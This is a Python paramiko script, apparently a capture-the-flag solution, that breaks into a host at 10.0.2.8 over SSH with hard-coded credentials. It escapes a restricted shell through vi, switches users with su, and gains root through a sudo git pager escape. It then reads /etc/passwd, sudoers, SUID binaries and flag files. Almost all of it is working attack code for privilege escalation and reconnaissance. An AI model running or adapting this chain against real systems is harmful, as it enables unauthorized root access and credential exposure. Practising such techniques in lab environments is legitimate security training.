#!/usr/bin/env python3
import time, select, paramiko

host, port = "10.0.2.8", 7744

def drain(chan, wait=1.0):
    end = time.time() + wait
    buf = b""
    while time.time() < end:
        r, _, _ = select.select([chan], [], [], 0.2)
        if r:
            try:
                d = chan.recv(65535)
            except Exception:
                break
            if not d:
                break
            buf += d
            end = time.time() + 0.4
    print(buf.decode(errors="replace"), end="")

c = paramiko.SSHClient()
c.set_missing_host_key_policy(paramiko.AutoAddPolicy())
c.connect(host, port=port, username="tom", password="parturient",
          timeout=15, allow_agent=False, look_for_keys=False)
chan = c.invoke_shell(width=200, height=50)
drain(chan, 1.2)
chan.send("vi\n"); time.sleep(1.2); drain(chan, 0.6)
chan.send(":set shell=/bin/bash\n"); time.sleep(0.3)
chan.send(":shell\n"); time.sleep(1.0); drain(chan, 0.6)
chan.send("export PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin\n"); time.sleep(0.4)
chan.send("su jerry\n"); time.sleep(1.0); drain(chan, 0.6)
chan.send("adipiscing\n"); time.sleep(1.2); drain(chan, 0.8)
chan.send("sudo /usr/bin/git -p help config\n"); time.sleep(2.5); drain(chan, 1.5)
chan.send("!/bin/sh\n"); time.sleep(1.5); drain(chan, 1.0)

cmds = [
    "id; hostname; cat /etc/os-release 2>/dev/null; uname -a",
    "cat /etc/passwd",
    "ls -la /home; ls -la /home/tom /home/jerry",
    "cat /home/tom/flag3.txt",
    "git --version",
    "grep -vE '^\\s*(#|$)' /etc/sudoers",
    "find / -xdev -perm -4000 -type f 2>/dev/null",
    "ss -tlnp 2>/dev/null || netstat -tlnp 2>/dev/null",
    "ls -la /root; echo ---; cat /root/final-flag.txt",
]
for cmd in cmds:
    chan.send(cmd + "\n"); time.sleep(2.0); drain(chan, 2.0)
c.close()
